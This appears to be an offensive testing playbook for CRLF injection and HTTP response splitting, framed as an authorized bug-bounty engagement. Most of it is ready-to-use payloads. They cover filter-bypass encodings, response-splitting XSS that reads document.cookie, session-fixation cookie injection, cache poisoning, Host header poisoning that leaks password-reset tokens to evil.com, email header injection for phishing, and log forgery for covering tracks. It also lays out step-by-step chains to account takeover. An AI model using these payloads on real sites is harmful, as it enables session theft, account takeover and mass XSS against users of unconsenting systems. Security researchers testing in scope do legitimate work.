# CRLF Injection & HTTP Response Splitting — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **HTTP Response Splitting** — User input reflected in HTTP response headers
2. **Header Injection** — Input injected into Location, Set-Cookie, or custom headers
3. **Redirect Parameters** — URL parameters reflected in Location header without sanitization
4. **Cookie Setting** — User input used in Set-Cookie header value
5. **Log Injection** — CRLF in input written to log files (fake log entries, XSS in log viewers)
6. **Email Header Injection** — CRLF in email fields (To, CC, BCC, Subject, From)
7. **Custom Headers** — User input placed in X-Custom-*, Content-Disposition, or other headers
8. **Multipart Boundaries** — CRLF in multipart form data boundary manipulation
9. **WebSocket Handshake** — CRLF in WebSocket upgrade headers

## Testing Methodology

### Step 1: Basic CRLF Payloads
```
%0d%0aInjected-Header: value
%0aInjected-Header: value
%0dInjected-Header: value
%0d%0a%0d%0a<html>injected body</html>
\r\nInjected-Header: value
\nInjected-Header: value
```

### Step 2: Encoding Variations
```
# Standard URL encoding
%0d%0a
%0D%0A
%0a (LF only — works on many servers)
%0d (CR only)

# Double encoding (bypass WAF/filter)
%250d%250a
%25%30%64%25%30%61
%250a

# Unicode CRLF (Webkit/Chrome bypass)
%E5%98%8D%E5%98%8A  (U+560D U+560A)

# UTF-8 overlong encoding
%C4%8D%C4%8A

# Null byte + CRLF
%00%0d%0a

# Mixed encoding
%0D%0AHeader:%20value
%0d%0a%20Header:%20value  (space prefix for header continuation)

# Triple encoding
%25250d%25250a

# Unicode normalization
\u000d\u000a
čĊ
```

### Step 3: HTTP Response Splitting

**Inject into redirect parameter → XSS:**
```
# Double CRLF to start response body
?redirect=http://target.com%0d%0a%0d%0a<script>alert(document.cookie)</script>

# Full response injection
?url=http://target.com%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2050%0d%0a%0d%0a<script>alert(1)</script>

# In Location header
?next=/dashboard%0d%0aSet-Cookie:%20evil=true%0d%0a%0d%0a<img src=x onerror=alert(1)>
```

**Cookie Injection:**
```
# Set arbitrary cookies
%0d%0aSet-Cookie:%20admin=true
%0d%0aSet-Cookie:%20role=admin;%20Path=/;%20HttpOnly
%0d%0aSet-Cookie:%20session=attacker_controlled_session

# Chain with session fixation
%0d%0aSet-Cookie:%20JSESSIONID=attacker_session_id
%0d%0aSet-Cookie:%20PHPSESSID=attacker_session_id
%0d%0aSet-Cookie:%20csrftoken=known_value  (CSRF token fixation)
```

**Cache Poisoning via Header Injection:**
```
%0d%0aX-Forwarded-Host:%20evil.com
%0d%0aX-Forwarded-Proto:%20http
%0d%0aX-Original-URL:%20/admin
# If response is cached, all users get poisoned response
```

### Step 4: Host Header Attacks

**Password Reset Poisoning:**
```
POST /password-reset HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# If app uses Host header to generate reset link:
# Reset link becomes: https://evil.com/reset?token=SECRET
# Victim clicks link → token sent to attacker's server
```

**Duplicate Host Headers:**
```
Host: target.com
Host: evil.com
# Some servers use first, some use last, some concatenate
```

**Host Header with Port:**
```
Host: target.com:@evil.com
Host: target.com#@evil.com
Host: evil.com%23@target.com
```

**Absolute URL Override:**
```
GET https://evil.com/path HTTP/1.1
Host: target.com
# Some servers prioritize absolute URL over Host header
```

### Step 5: Email Header Injection
```
# In email contact form — To field:
attacker@evil.com%0aCc:victim@target.com
attacker@evil.com%0aBcc:victim@target.com
attacker@evil.com%0aSubject:Phishing%0a%0aMalicious email body

# In Subject field:
Normal Subject%0aCc:victim@target.com
Normal Subject%0aBcc:all-users@target.com

# In From field:
admin@target.com%0aReply-To:attacker@evil.com

# MIME injection — attach file or change content:
Normal Subject%0aContent-Type: multipart/mixed; boundary=evil%0a--evil%0aContent-Type: text/html%0a%0a<html>phishing</html>%0a--evil--
```

### Step 6: Log Injection/Forgery
```
# Inject fake log entries
username=admin%0a[2024-01-01 00:00:00] Login successful from 127.0.0.1
# Covers tracks or frames other users

# XSS in log viewers
username=admin%0a<script>alert(1)</script>
# If admin panel renders logs as HTML
```

### Step 7: Server-Specific Behaviors

**Nginx:**
- Strips %0a from most headers by default
- But allows %0d (CR only) in some configurations
- Proxy_pass may forward injected headers upstream

**Apache:**
- Rejects %0d%0a in most header values since 2.4.x
- Older versions (< 2.4) vulnerable to response splitting
- mod_rewrite rules may allow CRLF in rewritten URLs

**IIS:**
- Historically vulnerable to response splitting
- %0a usually sufficient without %0d
- ASP.NET Response.Redirect may be vulnerable if not using 3xx redirect

**Node.js (Express):**
- http module historically allowed CRLF in header values
- Fixed in modern versions but `res.writeHead()` with unsanitized input still risky
- Older Express redirect() vulnerable

**Tomcat:**
- sendRedirect() vulnerable in older versions
- %0d%0a in redirect URL = response splitting

### Step 8: Chaining Attacks

**CRLF → Session Fixation → Account Takeover:**
1. Find CRLF injection in redirect or any header-reflected param
2. Inject `Set-Cookie: SESSIONID=known_value`
3. Send victim link with CRLF payload
4. Victim authenticates with attacker's session ID
5. Attacker uses same session ID to access victim's account

**CRLF → XSS → Account Takeover:**
1. CRLF to inject HTML body after double CRLF
2. XSS payload steals cookies/tokens
3. Full account takeover via stolen session

**CRLF → Cache Poisoning → Mass XSS:**
1. Inject CRLF with XSS payload in cacheable response
2. Response is cached by CDN/reverse proxy
3. All subsequent visitors receive poisoned response with XSS
4. Mass session theft or defacement

**CRLF → Open Redirect:**
1. Inject `Location: https://evil.com` header via CRLF
2. Browser follows redirect to attacker site
3. Chain with OAuth token theft

**Host Header Poisoning → Password Reset Theft:**
1. Send password reset request with poisoned Host header
2. App generates reset link using attacker's domain
3. Victim clicks link → reset token leaked to attacker
4. Attacker uses token to reset password

## Bypass Techniques

```
# When %0d%0a is filtered:
%0a                           (LF only — works on many servers)
%E5%98%8D%E5%98%8A           (Unicode bypass for Webkit)
%0d%20%0a                    (space between CR and LF)
%c0%8d%c0%8a                 (overlong UTF-8)
%0d%0a%09                    (CR LF TAB — header continuation)
%00%0d%0a                    (null byte prefix)

# When injection in URL path (not query):
/path%0d%0aHeader:value      (URL path CRLF)
/path%250d%250aHeader:value  (double encoded in path)
```

## Tools
```bash
# CRLFuzz — automated CRLF injection scanner
crlfuzz -u "https://target.com" -w urls.txt

# Manual Burp testing
# Match and Replace rule: add %0d%0a to all parameter values
# Check response headers for injected content
```

## References
- 31 CRLF/header injection writeups catalogued from bug bounty reports
- HTTP response splitting to XSS (HackerOne reports)
- Host header poisoning for password reset theft
- Email header injection for spam relay
- Cookie injection via CRLF for session fixation
- Unicode CRLF bypass (U+560D U+560A)
- Cache poisoning via header injection chains
